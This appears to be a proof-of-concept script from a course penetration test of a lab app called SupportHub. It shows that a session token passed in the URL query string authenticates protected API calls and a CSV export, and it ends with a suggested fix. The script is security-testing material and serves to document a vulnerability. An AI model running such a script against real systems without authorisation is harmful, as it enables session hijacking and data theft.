#!/usr/bin/env python3
"""
SupportHub - PoC: session token accepted in the URL
2IC80 penetration test | category: Session management | Finding #5

app.py:202 reads the session token from the ?token= query string as well as
from the Authorization header, and the UI builds CSV-export and document-
download links with the token inline (index.html:22, index.html:42). A session
token placed in a URL leaks through browser history, bookmarks, the Referer
header sent to third-party sites, and server/proxy access logs -- any of which
hands an attacker a 7-day, non-rotating, fully privileged session.

    python3 poc_session_management.py
"""
import argparse
import poc_common as C


def run(base, token = None):
    if token is None:
        token = C.login(base, "admin@supporthub.test")
        print("[*] obtained a session token: %s (length %d, valid 7 days, never rotated)\n"
            % (token, len(token)))
    else:
        print("using token: %s" % (token))

    # 1. A fully protected API call authenticated ONLY by the URL (no header).
    print("[1] protected request with the token in the URL and NO Authorization header")
    code, d = C.req("GET", base + "/api/me?token=" + token)   # note: req() sends no auth header
    email = (d.get("user") or {}).get("email") if isinstance(d, dict) else d
    print("    GET /api/me?token=%s  ->  HTTP %s  (authenticated as %s)" % (token, code, email))
    if code == 200:
        print("    VULN: the whole session is usable from the URL alone")

    # 2. The export link the UI itself generates carries the token in the URL.
    print("\n[2] the CSV export link the UI builds (index.html:22) embeds the token")
    code, d = C.req("GET", base + "/api/export/tickets.csv?token=" + token)
    rows = len(str(d).splitlines()) if code == 200 else 0
    print("    GET /api/export/tickets.csv?token=%s  ->  HTTP %s  (%d CSV rows returned)" % (token, code, rows))
    print("    this exact URL -- token included -- is written to browser history,")
    print("    bookmarks, the Referer header sent onward, and every proxy/access log.")


def main():
    ap = argparse.ArgumentParser(description=__doc__.strip().splitlines()[0])
    ap.add_argument("--url", default=C.DEFAULT_URL, help="target server (default: %(default)s)")
    ap.add_argument("--token", default=None, help="target server (default: None)")
    args = ap.parse_args()

    print("=" * 72)
    print("  SupportHub PoC | session token exposure via URL")
    print("=" * 72)
    print("[*] target: %s\n" % args.url)
    run(args.url, args.token)
    print("\n" + "-" * 72)
    print("  Fix: accept the token only from the Authorization header; for file")
    print("       downloads issue a short-lived, single-use download token; shorten")
    print("       session lifetime and rotate on privilege change.")
    print("-" * 72)


if __name__ == "__main__":
    main()
